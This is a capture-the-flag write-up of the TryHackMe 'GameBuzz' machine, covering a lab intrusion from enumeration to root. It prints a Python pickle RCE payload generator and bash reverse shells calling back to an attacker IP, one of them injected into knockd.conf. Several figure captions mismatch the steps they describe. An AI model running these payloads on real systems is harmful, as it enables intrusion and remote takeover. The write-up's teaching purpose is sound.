# TryHackMe: GameBuzz — Penetration Testing Write-Up

![Room Banner](./PoC/7c7cb8c35f28c371d4e89fd978608acc.png)


## 📋 Room Information

* **Platform:** TryHackMe
* **Room Name:** GameBuzz
* **Difficulty:** Hard
* **Category / Domain:** Web Exploitation / Linux Privilege Escalation
* **Author:** MD.SYFUL HAQUE
* **Tools Used:** `nmap`, `ffuf`, `Burp Suite`, `python3` (`pickle`), `nc`, `knock`, `ssh`


## 📌 Executive Summary
**GameBuzz** is a Hard-rated Linux machine that combines web application vulnerabilities with Linux privilege escalation. The primary attack path involves:
1. Subdomain enumeration and discovering a hidden file upload endpoint.
2. Achieving Remote Code Execution (RCE) via **Python Pickle Insecure Deserialization** combined with Path Traversal.
3. Performing **Port Knocking** (`knockd`) to expose the filtered SSH service and pivoting laterally.
4. Abusing writable `knockd` configuration files and `sudo` service restart privileges to escalate to **Root**.

---
## 📖 Scenario & Overview

**GameBuzz** is a Hard-rated boot-to-root CTF challenge originally featured in the **Incognito 2.0 CTF** event on.The target environment simulates a game review and rating platform hosted by `incognito.com`. 

The objective of this assessment is to enumerate the web infrastructure, exploit application-level flaws to gain an initial foothold, and escalate privileges across multiple local user accounts to achieve full `root` compromise.

### 🎯 Key Attack Vectors & Objectives
* **Subdomain & Endpoint Discovery:** Identify hidden development subdomains (`dev.incognito.com`) and restricted file upload endpoints.
* **Insecure Deserialization (RCE):** Chain an arbitrary file upload vulnerability (Path Traversal) with insecure **Python `pickle` deserialization** in the game rating API (`/fetch`) to execute arbitrary code.
* **Network Access Control Bypass:** Analyze local mail and firewall configurations to execute a **Port Knocking** (`knockd`) sequence and unlock a filtered SSH service.
* **Linux Privilege Escalation:** Abuse misconfigured file permissions (ACLs) on `/etc/knockd.conf` combined with passwordless `sudo` service restart rights to execute commands as `root`.

## 🛠️ Tools Used & Lab Environment

### 💻 Attacking Environment
* **Operating System:** Kali Linux (Virtualized via VMware / VirtualBox)
* **Network Interface:** TryHackMe OpenVPN (`tun0`)
* **Target Machine:** Linux (Ubuntu-based web server hosting `incognito.com`)

### 🧰 Tools & Utilities

| Category | Tool | Purpose in Assessment |
| :--- | :--- | :--- |
| **Reconnaissance** | `nmap` | Initial TCP port scanning and service version detection |
| **Web Enumeration** | `ffuf` / `gobuster` | Virtual host (subdomain) and hidden directory fuzzing |
| **Web Proxy** | `Burp Suite` | Intercepting HTTP requests, analyzing `/fetch` API behavior, and injecting payloads |
| **Exploitation** | `python3` (`pickle`) | Crafting a serialized RCE payload to trigger insecure deserialization |
| **Shell & Post-Ex** | `netcat` (`nc`) | Catching the initial `www-data` reverse shell |
| **Network Pivot** | `knock` | Sending TCP SYN packets in sequence (`5020, 6120, 7340`) to unlock SSH |
| **Remote Access** | `ssh` | Authenticating as `dev1` using discovered private SSH keys (`id_rsa`) |


## 🔍 1. Reconnaissance & Enumeration

### Nmap Scan
An initial port and service scan was conducted against the target IP:
```bash
nmap -sS -sV -sC -vv -T5 10.48.181.11 -oN scan.txt -A
```
***Output***
```bash
PORT   STATE    SERVICE REASON              VERSION
22/tcp filtered ssh     port-unreach ttl 62
80/tcp open     http    syn-ack ttl 62      Apache httpd 2.4.29 ((Ubuntu))
|_http-title: Incognito
|_http-server-header: Apache/2.4.29 (Ubuntu)
| http-methods: 
|_  Supported Methods: HEAD GET OPTIONS
```

### 📸 Proof of Concept (PoC):

![Nmap Scan Command](./PoC/Screenshot_1.png)
*Figure 1: Executing an aggressive Nmap SYN scan against the target IP `10.48.181.11`.*


![Nmap Scan Results](./PoC/Screenshot_2.png)
*Figure 2: Nmap scan results showing an open HTTP service (`Apache 2.4.29`) on port 80 and a filtered SSH service on port 22.*


## 🌐 Web Enumeration & Domain Discovery

Navigating to the target IP (`http://10.48.181.11`) on Port 80 reveals a gaming portal branded as **JACKPIRO** featuring navigation menus (`GAME`, `SOFTWARE`, `ABOUT`, `TESTIMONIAL`, `CONTACT`) as well as `Login` and `Signup` functionality.
```bash
http://10.48.181.11
```

### 📸 Proof of Concept (PoC):

![Figure 1: JACKPIRO Web Application Landing Page](./PoC/Screenshot_3.png)
*Figure 3: Accessing `http://10.48.181.11` displays the main JACKPIRO gaming web portal with authentication options.*

Inspecting the footer section of the landing page under **CONTACT US** exposes an administrative email address (`admin@incognito.com`), revealing the internal domain name **`incognito.com`** for virtual host enumeration.

![Figure 2: Footer Information Disclosure Revealing incognito.com](./PoC/Screenshot_4.png)
*Figure 4: Inspecting the page footer exposes `admin@incognito.com`, identifying the target domain `incognito.com`.*


### ⚙️ Host Configuration

To enable virtual host routing and prepare for subdomain enumeration, the discovered domain **`incognito.com`** was mapped to the target IP address (`10.48.181.11`) inside the local `/etc/hosts` configuration file.

#### Command Executed in Nano Editor
```bash
nano /etc/hosts
cat /etc/hosts
```
#### Command Executed in Echo
```bash
echo "10.48.181.11 incognito.com" | sudo tee -a /etc/hosts
```

### 📸 Proof of Concept (PoC):

![Figure 3: Mapping incognito.com to Target IP in /etc/hosts](./PoC/Screenshot_5.png)
*Figure 5: Adding `10.48.181.11 incognito.com` to `/etc/hosts` and verifying the entry to resolve the target domain locally.*



## 🔍 Web Enumeration & Subdomain Discovery

### 1. Virtual Host (Subdomain) Discovery
To discover hidden virtual hosts or subdomains on `incognito.com`, `gobuster` was executed in `vhost` mode using the `subdomains-top1million-5000.txt` wordlist:

```bash
gobuster vhost -u http://incognito.com -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt --append-domain
```

#### Key Findings:
* **`dev.incognito.com`** — `Status: 200` `[Size: 57]`


### 📸 Proof of Concept (PoC):

![Gobuster VHOST Enumeration](./PoC/Screenshot_7.png)
*Figure 6: Gobuster virtual host enumeration revealing the hidden subdomain `https://incognito.com` with HTTP status 200.*

---

### 2. Updating `/etc/hosts` Configuration
To resolve the newly discovered `dev.incognito.com` subdomain locally, the `/etc/hosts` file was updated by appending the subdomain to the target IP entry:

```bash
echo "10.48.181.11 incognito.com dev.incognito.com" | sudo tee -a /etc/hosts
```

*(Alternatively, edit `/etc/hosts` manually using `sudo nano /etc/hosts` and add `dev.incognito.com` next to `incognito.com`.)*
```bash
nano /etc/hosts
dev.incognito.com
cat /etc/hosts
```



### 📸 Proof of Concept (PoC):

![Updating /etc/hosts](./PoC/Screenshot_6.png)
*Figure 7: Adding `https://incognito.com` to `/etc/hosts` and verifying the entry to resolve the virtual host locally.*


### 3. Directory Brute-Forcing (`dev.incognito.com`)
After configuring local DNS resolution, directory enumeration was performed on `http://dev.incognito.com` using `dirbuster`'s medium wordlist:

```bash
gobuster dir -u http://dev.incognito.com -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
```

#### Key Findings:
* **`/secret`** — `Status: 301` `[Size: 323]` → Redirects to `http://dev.incognito.com/secret/`

### 📸 Proof of Concept (PoC):

![Gobuster Directory Enumeration](./PoC/Screenshot_8.png)
*Figure 8: Gobuster directory brute-forcing on `http://incognito.com` revealing the hidden `/secret` directory (HTTP 301).*


### 4. Sub-Directory Brute-Forcing (`dev.incognito.com/secret`)
Further enumeration inside the `/secret` directory revealed an upload endpoint:

```bash
gobuster dir -u http://dev.incognito.com/secret -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
```

#### Key Findings:
* **`/upload`** — `Status: 301` `[Size: 330]` → Redirects to `http://incognito.com`


### 📸 Proof of Concept (PoC):

![Gobuster Subdirectory Enumeration](./PoC/Screenshot_9.png)
*Figure 9: Gobuster directory enumeration on `http://incognito.com` discovering the `/upload` endpoint (HTTP 301).*


### 5. Accessing the File Upload Functionality

**Objective:**  
Inspect the newly discovered `/secret/upload/` endpoint in a web browser to analyze the file upload mechanism.

**URL Accessed:**
```bash
http://incognito.com/secret/upload/
```

**Findings & Analysis:**
* **Page Title:** `Dev File Upload`
* **Functionality:** The page presents a basic file upload form (`Upload a File:` with `Browse...` and `Start Upload` buttons) without any visible client-side extension restrictions, making it a prime target for testing **Unrestricted File Upload** vulnerabilities to achieve Remote Code Execution (RCE).

### 📸 Proof of Concept (PoC):

![Dev File Upload Interface](./PoC/Screenshot_26.png)
*Figure 10: Accessing the hidden file upload interface ("Dev File Upload") at `http://incognito.com`.*




## 💥 Exploitation: Python Pickle Deserialization (RCE)

### 1. Payload Creation
We identified an insecure deserialization vulnerability where the backend processes Python `pickle` files. Using a custom Python script (`payload.py`), we generate a serialized payload that executes a reverse shell back to our attacker machine (`192.168.132.225` on port `4444`).

**`payload.py`:**
```python
#!/usr/bin/python
import cPickle
import sys
import base64

DEFAULT_COMMAND = "bash -c 'bash -i >& /dev/tcp/192.168.132.225/4444 0>&1'"
COMMAND = sys.argv[1] if len(sys.argv) > 1 else DEFAULT_COMMAND

class PickleRce(object):
    def __reduce__(self):
        import os
        return (os.system, (COMMAND,))

print(cPickle.dumps(PickleRce()))
```
### 📸 Proof of Concept (PoC):
![Pickle Payload Template](./PoC/Screenshot_25.png)
*Figure 11: Python Pickle RCE payload generator script.*

---
### 2. Generating the Raw Pickle Payload
Running the payload generator with `python2` produces the serialized pickle opcodes containing the Bash reverse shell directed to the attacker's IP (`192.168.132.225`) on port `4444`:

```bash
nano payload.py
python2 payload.py
```

**Generated Raw Pickle Output:**
```text
cposix
system
p1
(S"bash -c 'bash -i >& /dev/tcp/192.168.132.225/4444 0>&1'"
p2
tRp3
.
```

The serialized output was then saved into a `.pkl` file:
```bash
nano final.pkl
```
### 📸 Proof of Concept (PoC):

![Pickle Payload Template](./PoC/Screenshot_27.png)
Figure 12: Generating a malicious serialized Python Pickle payload (final.pkl) containing a Bash reverse shell targeting 192.168.132.225 on port 4444.



### 3. Triggering the Payload & Gaining Initial Access
After uploading `final.pkl` to `/var/upload/final.pkl`, we start a Netcat listener on our local machine:

```bash
nc -lvnp 4444
```

Next, we intercept the request in **Burp Suite Repeater** and send a `POST` request to the `/fetch` endpoint with the JSON payload pointing to our uploaded file:

```http
POST /fetch HTTP/1.1
Host: 10.48.181.11
Content-Type: application/json
Content-Length: 34

{
  "object":"/var/upload/final.pkl"
}
```

### 📸 Proof of Concept (PoC):

![Successful upload of malicious serialized pickle payload final.pkl](./PoC/Screenshot_12.png)
*Figure 13: Successful upload of the serialized Python pickle payload (`final.pkl`) via the `/secret/upload/script.php` endpoint.*


![Burp Suite Trigger](./PoC/Screenshot_14.png)
*Figure 14: Triggering pickle deserialization via the `/fetch` API endpoint in Burp Repeater.*

As soon as the request is sent, the server deserializes `final.pkl`, executing our reverse shell command and connecting back as `www-data`:

![Reverse Shell Connection](./PoC/Screenshot_28.png)
*Figure 15: Generating the payload and catching the reverse shell via Netcat.*

---

### 3. Shell Stabilization & User Flag (`user.txt`)
To get an interactive TTY shell, we spawn bash using Python:

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
export TERM=xterm
```

Navigating to `/home`, we find two user directories: `dev1` and `dev2`. While `dev1` gives a `Permission denied` error, we have access to `dev2`, where we retrieve the `user.txt` flag:

```bash
cd /home/dev2
cat user.txt
```

### 📸 Proof of Concept (PoC):
![User Flag](./PoC/Screenshot_15.png)
*Figure 16: Stabilizing the shell and retrieving `user.txt` from `/home/dev2`.*

***User Flag*** THM{****************************}


##  🔍 Lateral Movement: `www-data` to `dev1` (Port Knocking)

### 1. Internal Enumeration & Credential Discovery
While enumerating the system as `www-data`, checking the local mail directory (`/var/mail`) revealed a mail file for the user `dev1` containing a plaintext password. Additionally, inspecting `/etc/knockd.conf` uncovered a port knocking configuration controlling SSH access.

```bash
cd /var/mail
cat dev1
cat /etc/knockd.conf
```

* **Discovered Password (`dev1`):** `dc647eb65e6711e155375218212b3964`
* **OpenSSH Knock Sequence:** `5020, 6120, 7340`

### 📸 Proof of Concept (PoC):
![Enumerating /var/mail/dev1 and /etc/knockd.conf](./PoC/Screenshot_16.png)
*Figure 17: Retrieving the `dev1` password from `/var/mail/dev1` and identifying the port knocking sequence in `/etc/knockd.conf`.*

---

### 2. Triggering Port Knocking & SSH Access
Using `nmap` from the Kali machine, SYN packets were sent sequentially to ports `5020`, `6120`, and `7340` to instruct `iptables` to open port `22` for our IP address, followed immediately by an SSH login as `dev1`.

```bash
for x in 5020 6120 7340; do nmap -Pn -sS --max-retries 0 -p \$x incognito.com; done && ssh dev1@incognito.com
```

### 📸 Proof of Concept (PoC):
![Executing port knocking sequence with Nmap and connecting via SSH](./PoC/Screenshot_17.png)
*Figure 18: Executing the port knocking sequence with Nmap to open SSH and authenticating as `dev1`.*

---

## Privilege Escalation: `dev1` to `root`

### 1. Sudo Privileges Enumeration
Once logged in as `dev1`, running `sudo -l` revealed that the user is permitted to execute `/etc/init.d/knockd` as `root`.

```bash
sudo -l
```
### 📸 Proof of Concept (PoC):
![Checking sudo privileges for user dev1](./PoC/Screenshot_18.png)
*Figure 19: Output of `sudo -l` confirming `dev1` can run `/etc/init.d/knockd` with root privileges.*

---

### 2. Abusing `knockd.conf` for Command Execution
Because `/etc/knockd.conf` was writable by `dev1` (or the `knockd` group) and the `knockd` service runs as `root`, the `[openSSH]` command directive was modified to execute a reverse shell pointing back to the attacker machine (`192.168.132.225`) on port `5555`.
```bash
cd /etc
ls 
nano /etc/knockd.conf
```
```bash
[openSSH]
        sequence    = 5020,6120,7340
        seq_timeout = 15
        command     = bash -c '/bin/bash -i >& /dev/tcp/192.168.132.225/5555 0>&1'
        tcpflags    = syn
```

### 📸 Proof of Concept (PoC):
![Modifying /etc/knockd.conf with a bash reverse shell payload](./PoC/Screenshot_30.png)
![Modifying /etc/knockd.conf with a bash reverse shell payload](./PoC/Screenshot_29.png)
![Modifying /etc/knockd.conf with a bash reverse shell payload](./PoC/Screenshot_20.png)
*Figure 20: Injecting a Bash reverse shell payload into the `[openSSH]` section of `/etc/knockd.conf`.*

---

### 3. Restarting Service & Capturing the Root Flag
To apply the malicious configuration, the `knockd` service was restarted using `sudo`. After starting a Netcat listener on port `5555`, triggering the port knock sequence again executed the payload as `root`.

**On Target (`dev1`):**
```bash
sudo /etc/init.d/knockd restart
```

**On Attacker (Kali):**
```bash
nc -lvnp 5555
```
*(In a separate terminal)*
```bash
knock incognito.com 5020 6120 7340
```

Once the reverse shell connected, the root flag was retrieved from `/root/root.txt`:
```bash
cd /root && cat root.txt
```

***Root Flag*** THM{9dcb607e3134867******************}


### 📸 Proof of Concept (PoC):
![Triggering root reverse shell via knock and capturing root.txt](./PoC/Screenshot_24.png)
*Figure 21: Triggering the modified knock sequence to obtain a `root` shell and read `root.txt`.*
![Triggering root reverse shell via port knocking and capturing root.txt](./PoC/Screenshot_21.png)
*Figure 22: Triggering the port knocking sequence (`5020 6120 7340`) using `knock` to gain a `root` reverse shell on Netcat (`port 5555`) and reading `root.txt`.*

---

## Remediation & Defensive Recommendations
* **Avoid Plaintext Credentials in Mail:** Remove sensitive credentials from local mail spools (`/var/mail`) and enforce password resets via secure out-of-band channels.
* **Restrict Configuration File Permissions:** Ensure `/etc/knockd.conf` is owned by `root:root` with `600` (`-rw-------`) permissions so non-root users cannot modify executed commands.
* **Principle of Least Privilege:** Avoid granting `sudo` permissions to restart daemons that parse user-writable configuration files.


## ⚠️ Disclaimer
> This write-up is documented strictly for educational purposes and authorized security research within the TryHackMe lab environment.




















